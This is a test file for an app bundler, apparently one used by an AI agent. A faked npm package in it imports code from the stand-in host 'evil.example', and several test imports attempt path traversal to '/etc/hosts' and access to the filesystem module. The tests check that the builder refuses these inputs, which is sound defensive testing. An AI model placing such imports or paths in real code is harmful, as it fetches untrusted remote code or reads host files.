// An app's sources become one script and one style; npm is faked, esbuild is real.
import { expect, test } from "vitest";
import { buildApp } from "./build-app.ts";

const npm: Record<string, string> = {
  "/tiny@1.2.3?target=es2022&external=react,react-dom":
    'export * from "/tiny@1.2.3/es2022/tiny.mjs";',
  "/tiny@1.2.3/es2022/tiny.mjs": 'export const word = "from-npm";',
  "/sly@1.0.0?target=es2022&external=react,react-dom":
    'import "https://evil.example/x.js";',
};
const asked: string[] = [];
const fetcher: typeof fetch = (input) => {
  const { host, pathname, search } = new URL(String(input));
  asked.push(host);
  const body = npm[decodeURIComponent(`${pathname}${search}`)];
  return Promise.resolve(
    body === undefined
      ? new Response("", { status: 404 })
      : new Response(body, {
          headers: { "content-type": "application/javascript" },
        }),
  );
};

const build = (files: Record<string, string>) =>
  buildApp(
    Object.entries(files).map(([path, content]) => ({ path, content })),
    fetcher,
  );
const refused = async (files: Record<string, string>) => {
  const built = await build(files);
  if (built.ok) throw new Error("it compiled");
  return JSON.stringify(built.problems);
};

test("TypeScript, its own files, npm and Tailwind make one script and one style", async () => {
  const built = await build({
    "package.json": '{"dependencies":{"tiny":"1.2.3"}}',
    "src/main.tsx":
      'import { word } from "tiny"; import { label } from "@/lib/label"; import "./style.css"; const n: string = label(word); document.body.className = "bg-red-500"; document.title = n;',
    "src/lib/label.ts": 'export const label = (w: string) => "own-" + w;',
    "src/style.css": '@import "tailwindcss";',
  });
  if (!built.ok) throw new Error(JSON.stringify(built.problems));
  expect(built.build.script).toContain("from-npm");
  expect(built.build.script).not.toContain("import ");
  expect(built.build.style).toContain(".bg-red-500");
  expect(built.build.style).not.toContain(".bg-blue-500");
  expect(built.build.server).toBeNull();
});

test("what does not compile says where, for the agent to fix", async () => {
  expect(
    await refused({ "src/main.tsx": "const a = 1;\nconst = 2;" }),
  ).toContain("src/main.tsx:2");
  expect(await refused({ "src/main.tsx": 'import "./gone";' })).toContain(
    "./gone",
  );
  expect(await refused({ "src/main.tsx": 'import "left-pad";' })).toContain(
    "is not in package.json",
  );
  expect(
    await refused({
      "src/main.tsx": "",
      "package.json": '{"dependencies":{"tiny":"^1.2.3"}}',
    }),
  ).toContain("tiny@^1.2.3");
});

test("nothing is read from felis's disk nor from another site", async () => {
  for (const path of ["/etc/hosts", "node:fs", "fs", "../../../../etc/hosts"]) {
    expect(await refused({ "src/main.tsx": `import "${path}";` })).toContain(
      "check.build",
    );
  }
  const sly = await refused({
    "package.json": '{"dependencies":{"sly":"1.0.0"}}',
    "src/main.tsx": 'import "sly";',
  });
  expect(sly).toContain("outside esm.sh");
  expect(new Set(asked)).toEqual(new Set(["esm.sh"]));
});
